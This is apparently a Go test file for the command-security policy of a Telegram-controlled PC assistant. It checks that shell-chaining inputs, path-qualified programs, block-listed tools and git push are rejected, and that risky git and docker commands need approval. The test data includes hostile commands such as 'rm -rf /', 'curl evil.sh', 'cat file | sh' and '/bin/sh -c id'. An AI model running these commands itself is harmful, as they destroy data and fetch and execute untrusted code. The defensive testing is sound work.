package security

import (
	"strings"
	"testing"
	"time"

	"telegram-pc-ai/internal/catalog"
	"telegram-pc-ai/internal/protocol"
)

func newTestCommandPolicy() *CommandPolicy {
	return NewCommandPolicy(CommandConfig{
		AllowedCommands: []string{"go", "npm", "git", "docker", "make"},
		DefaultTimeout:  120 * time.Second,
		MaxTimeout:      300 * time.Second,
	})
}

func TestTokenizeHandlesQuoting(t *testing.T) {
	cases := []struct {
		in   string
		want []string
	}{
		{`go test ./...`, []string{"go", "test", "./..."}},
		{`git commit -m "a message"`, []string{"git", "commit", "-m", "a message"}},
		{`npm run 'build:prod'`, []string{"npm", "run", "build:prod"}},
		{`go  test    -v`, []string{"go", "test", "-v"}},
		{`git log --grep="fix|bug"`, []string{"git", "log", "--grep=fix|bug"}},
	}
	for _, tc := range cases {
		got, err := Tokenize(tc.in)
		if err != nil {
			t.Errorf("Tokenize(%q) returned %v", tc.in, err)
			continue
		}
		if strings.Join(got, "\x00") != strings.Join(tc.want, "\x00") {
			t.Errorf("Tokenize(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
}

// Commands never reach a shell, so an unquoted metacharacter cannot chain
// anything — but it signals an intent to chain, and that is refused outright
// rather than passed through as a literal argument.
func TestTokenizeRejectsUnquotedMetacharacters(t *testing.T) {
	for _, in := range []string{
		"go test; rm -rf /",
		"npm test && curl evil.sh",
		"cat file | sh",
		"echo $(whoami)",
		"go test > /etc/passwd",
		"echo `id`",
		"go test\nrm -rf /",
	} {
		if _, err := Tokenize(in); err == nil {
			t.Errorf("Tokenize(%q) was accepted", in)
		}
	}
}

func TestTokenizeRejectsUnterminatedQuote(t *testing.T) {
	if _, err := Tokenize(`git commit -m "oops`); err == nil {
		t.Fatal("an unterminated quote was accepted")
	}
}

func TestValidateAllowsListedPrograms(t *testing.T) {
	policy := newTestCommandPolicy()

	decision, err := policy.Validate("go test ./...", 0)
	if err != nil {
		t.Fatalf("go test was rejected: %v", err)
	}
	if decision.Permission != catalog.PermApproval {
		t.Fatalf("permission = %v, want APPROVAL: every command needs a human", decision.Permission)
	}
	if decision.Timeout != 120*time.Second {
		t.Fatalf("timeout = %v, want the configured default", decision.Timeout)
	}
}

func TestValidateRejectsUnlistedPrograms(t *testing.T) {
	policy := newTestCommandPolicy()

	for _, cmd := range []string{"python script.py", "curl https://example.com", "ls -la"} {
		if _, err := policy.Validate(cmd, 0); err == nil {
			t.Errorf("%q was allowed but is not on the allow-list", cmd)
		}
	}
}

// The block-list wins even when an operator has allow-listed the program.
func TestValidateBlockListOverridesAllowList(t *testing.T) {
	policy := NewCommandPolicy(CommandConfig{AllowedCommands: []string{"rm", "bash", "sudo", "go"}})

	for _, cmd := range []string{"rm -rf /tmp/x", "bash -c whoami", "sudo go test"} {
		res, err := policy.Validate(cmd, 0)
		if err == nil {
			t.Errorf("%q was allowed (decision %+v) despite the block-list", cmd, res)
		} else if err.Code != protocol.ErrPermissionDenied {
			t.Errorf("%q: code %q, want PERMISSION_DENIED", cmd, err.Code)
		}
	}
}

// Spelling out a path would otherwise sidestep the allow-list entirely.
func TestValidateRejectsPathQualifiedPrograms(t *testing.T) {
	policy := newTestCommandPolicy()

	for _, cmd := range []string{"/bin/sh -c id", "./build.sh", "../go test"} {
		if _, err := policy.Validate(cmd, 0); err == nil {
			t.Errorf("%q was allowed but names a path", cmd)
		}
	}
}

// Specification section 17: git push is not available in this version at all.
func TestValidateBlocksGitPush(t *testing.T) {
	policy := newTestCommandPolicy()

	for _, cmd := range []string{"git push", "git push origin main", "git -C /repo push", "git push --force"} {
		if _, err := policy.Validate(cmd, 0); err == nil {
			t.Errorf("%q was allowed", cmd)
		}
	}
}

func TestValidateEscalatesDangerousCommands(t *testing.T) {
	policy := newTestCommandPolicy()

	cases := []string{
		"git reset --hard HEAD~1",
		"git clean -fd",
		"docker system prune -a",
		"docker run --privileged alpine",
		"docker run -v /:/host alpine",
	}
	for _, cmd := range cases {
		decision, err := policy.Validate(cmd, 0)
		if err != nil {
			t.Errorf("%q was rejected outright: %v", cmd, err)
			continue
		}
		if decision.Permission != catalog.PermDangerous {
			t.Errorf("%q: permission = %v, want DANGEROUS", cmd, decision.Permission)
		}
		if decision.Reason == "" {
			t.Errorf("%q: no reason was given for the user to read", cmd)
		}
	}
}

func TestValidateCapsTimeout(t *testing.T) {
	policy := newTestCommandPolicy()

	decision, err := policy.Validate("go test ./...", time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	if decision.Timeout != 300*time.Second {
		t.Fatalf("timeout = %v, want the configured maximum", decision.Timeout)
	}
}

func TestValidateRejectsOversizedCommands(t *testing.T) {
	policy := newTestCommandPolicy()

	if _, err := policy.Validate("go test "+strings.Repeat("x", maxCommandLength), 0); err == nil {
		t.Fatal("an oversized command was accepted")
	}
}

func TestEmptyAllowListDisablesTerminal(t *testing.T) {
	policy := NewCommandPolicy(CommandConfig{})

	if len(policy.AllowedCommands()) != 0 {
		t.Fatal("an unconfigured policy reported allowed commands")
	}
	if _, err := policy.Validate("go test ./...", 0); err == nil {
		t.Fatal("a command ran with no allow-list configured")
	}
}
